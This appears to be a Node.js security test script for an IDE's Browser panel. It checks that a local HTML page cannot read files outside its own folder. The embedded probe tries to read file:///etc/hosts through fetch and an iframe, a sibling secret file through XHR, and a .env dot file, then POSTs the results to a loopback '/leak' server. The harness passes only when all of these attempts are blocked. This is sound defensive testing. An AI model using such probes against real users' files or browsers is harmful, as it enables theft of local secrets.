#!/usr/bin/env node
// IDX-1333 (security review 22 Nov, finding 3): a local HTML page opened in the Browser panel reads only its own folder tree.
//
//   pnpm build && node --no-warnings scripts/live/local-page-scope-check.mjs [outDir]      (pnpm live:pagescope)
//
// Hidden scratch IDX Dev (fake driver, scratch data dir and HOME, CDP only; nothing reaches the screen, no network beyond loopback).
// A report folder is written into the scratch HOME: index.html with its own css, a module script, an image and a data file, plus a
// probe that tries to read files OUTSIDE its folder the three ways the review named, and to send what it read to a loopback server:
//   A fetch('file:///etc/hosts')                    B XHR to a sibling file outside the page's folder (relative ../ and absolute)
//   C <iframe src="file:///etc/hosts"> and its text  D a dot file inside the folder (.env)   E POST of what it read to another origin
// The page is opened as a chat link opens it (window.idx.browser.open with the file:// address). Checks: every outside read fails,
// nothing reaches the loopback server, the report still renders (css, module js, image, its own data), and the panel's address
// still shows the file path. Exit 0 only when every check passes.
import { mkdirSync, mkdtempSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { pathToFileURL } from 'node:url';
import { hostRpc, launch, livePorts, log, openAllProjects, rendererFor, results, stallWatch, step, until, Cdp } from './lib.mjs';

const OUT = process.argv[2] ?? mkdtempSync(join(tmpdir(), 'idx-pagescope-'));
mkdirSync(OUT, { recursive: true });
const DIR = mkdtempSync(join(tmpdir(), 'idx-pagescope-scratch-'));
const PORTS = await livePorts(['cdp', 'inspector']);
const WAIT = 20000;
const { list, check } = results();

const hits = [];
const sink = createServer((req, res) => {
  let body = '';
  req.on('data', (c) => { body += c; });
  req.on('end', () => { hits.push({ method: req.method, url: req.url, bytes: body.length }); res.setHeader('access-control-allow-origin', '*'); res.end('ok'); });
});
await new Promise((r) => sink.listen(0, '127.0.0.1', r));
const SINK = `http://127.0.0.1:${sink.address().port}`;

const HOME = join(DIR, 'home');
const ROOT = join(HOME, 'reports', 'bench');
const SECRET = join(HOME, 'reports', 'outside', 'secret.txt');
const w = (abs, body) => { mkdirSync(join(abs, '..'), { recursive: true }); writeFileSync(abs, body); };
w(SECRET, 'TOP-SECRET-OUTSIDE');
w(join(ROOT, '.env'), 'TOKEN=dot-file-inside');
w(join(ROOT, 'style.css'), 'body { color: rgb(1, 2, 3); }');
w(join(ROOT, 'app.js'), 'import { n } from "./lib/n.js"; window.__mod = n;');
w(join(ROOT, 'lib', 'n.js'), 'export const n = 42;');
w(join(ROOT, 'img', 'dot.svg'), '<svg xmlns="http://www.w3.org/2000/svg" width="7" height="7"><rect width="7" height="7"/></svg>');
w(join(ROOT, 'data.json'), '{"rows":3}');
const PROBE = `
const out = {};
const read = (p) => p.then((t) => 'READ ' + String(t).slice(0, 40)).catch((e) => 'BLOCKED ' + (e && e.message || e));
const xhr = (u) => new Promise((res) => { try { const x = new XMLHttpRequest(); x.open('GET', u); x.onload = () => res(x.status >= 200 && x.status < 300 && x.responseText ? 'READ ' + x.responseText.slice(0, 40) : 'BLOCKED status ' + x.status); x.onerror = () => res('BLOCKED error'); x.send(); } catch (e) { res('BLOCKED ' + e.message); } });
window.__probe = (async () => {
  out.A_fetchEtcHosts = await read(fetch('file:///etc/hosts').then((r) => r.text()));
  out.B_xhrSiblingRelative = await xhr('../outside/secret.txt');
  out.B_xhrSiblingAbsolute = await xhr(${JSON.stringify(pathToFileURL(SECRET).href)});
  out.C_iframeEtcHosts = await new Promise((res) => {
    const f = document.createElement('iframe'); f.src = 'file:///etc/hosts';
    const done = () => { try { const t = f.contentDocument && f.contentDocument.body && f.contentDocument.body.innerText; res(t ? 'READ ' + t.slice(0, 40) : 'BLOCKED empty'); } catch (e) { res('BLOCKED ' + e.message); } };
    f.onload = done; f.onerror = () => res('BLOCKED error'); setTimeout(done, 3000); document.body.appendChild(f);
  });
  out.D_dotFileInside = await read(fetch('./.env').then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.own_data = await read(fetch('./data.json').then((r) => r.ok ? r.text() : Promise.reject(new Error('status ' + r.status))));
  out.E_postOut = await read(fetch(${JSON.stringify(`${SINK}/leak`)}, { method: 'POST', body: JSON.stringify(out) }).then((r) => r.text()));
  out.render = { css: getComputedStyle(document.body).color, mod: window.__mod ?? null, img: document.getElementById('img').naturalWidth };
  return out;
})();
`;
w(join(ROOT, 'probe.js'), PROBE);
w(join(ROOT, 'index.html'), '<!doctype html><html><head><meta charset="utf-8"><title>Bench report</title><link rel="stylesheet" href="style.css"><script type="module" src="app.js"></script></head><body><h1>Bench report</h1><img id="img" src="img/dot.svg"><script src="probe.js"></script></body></html>');
const PAGE_URL = pathToFileURL(join(ROOT, 'index.html')).href;

let run;
const stop = stallWatch(120000, async () => { if (run) await run.close(); });
try {
  step('launch');
  run = await launch(DIR, PORTS);
  const host = await hostRpc(DIR);
  const proj = await host.call('project.createSandbox', { asProject: true, name: 'page scope' });
  host.close();
  const first = await until('first window', async () => (await run.main.eval('__idxWindows.list()'))[0], WAIT);
  const M = await rendererFor(PORTS, first.id);
  await openAllProjects(M);
  await until('project known', () => M.eval(`!!window.__idxTest.getState().projects[${JSON.stringify(proj.id)}]`), WAIT);

  step('open the local report');
  await M.eval(`window.idx.browser.open(${JSON.stringify(proj.id)}, ${JSON.stringify(PAGE_URL)})`);
  const target = await until('report page target', async () => {
    const t = (await (await fetch(`http://127.0.0.1:${PORTS.cdp}/json/list`)).json()).find((x) => x.type === 'page' && /\/index\.html$/.test(x.url) && !/renderer/.test(x.url));
    return t ?? null;
  }, WAIT);
  log('page loaded as', target.url);
  const P = await Cdp.open(target.webSocketDebuggerUrl);
  await until('probe defined', () => P.eval('typeof window.__probe === "object"'), WAIT);
  const r = await P.eval('window.__probe');
  P.close();
  log('probe results:', JSON.stringify(r, null, 1));
  writeFileSync(join(OUT, 'probe-results.json'), JSON.stringify({ loadedAs: target.url, results: r, sinkHits: hits }, null, 2));

  step('outside reads fail');
  const blocked = (v) => typeof v === 'string' && v.startsWith('BLOCKED');
  check('A fetch(file:///etc/hosts) fails', blocked(r.A_fetchEtcHosts), r.A_fetchEtcHosts);
  check('B XHR to a sibling file outside the folder fails (relative ../)', blocked(r.B_xhrSiblingRelative), r.B_xhrSiblingRelative);
  check('B XHR to the same file by its file:// address fails', blocked(r.B_xhrSiblingAbsolute), r.B_xhrSiblingAbsolute);
  check('C an iframe of file:///etc/hosts cannot be read', blocked(r.C_iframeEtcHosts), r.C_iframeEtcHosts);
  check('D a dot file inside the folder (.env) is not served', blocked(r.D_dotFileInside), r.D_dotFileInside);
  check('E nothing the page read reaches another origin (POST blocked, the sink saw no request)', blocked(r.E_postOut) && hits.length === 0, { post: r.E_postOut, hits });

  step('the report still renders');
  check('its own css applies', r.render?.css === 'rgb(1, 2, 3)', r.render);
  check('its own module script (and the module it imports) ran', r.render?.mod === 42, r.render);
  check('its own image loads', r.render?.img === 7, r.render);
  check('its own data file reads', typeof r.own_data === 'string' && r.own_data.startsWith('READ {"rows":3}'), r.own_data);
  const tabs = await run.main.eval(`__idxWindows.browserState(${JSON.stringify(proj.id)}).tabs.map((t) => t.url)`);
  check('the panel address still shows the file path (file://)', tabs.includes(PAGE_URL), tabs);
} catch (err) {
  check('harness ran to the end', false, String(err?.stack ?? err).slice(0, 600));
  if (run) log('app output tail:', run.output().slice(-1500));
} finally {
  stop();
  if (run) await run.close();
  sink.close();
}
writeFileSync(join(OUT, 'local-page-scope-check.json'), JSON.stringify(list, null, 2));
const passed = list.filter((x) => x.ok).length;
log(`${passed}/${list.length} passed — results in ${OUT}`);
process.exit(passed === list.length && list.length > 0 ? 0 : 1);
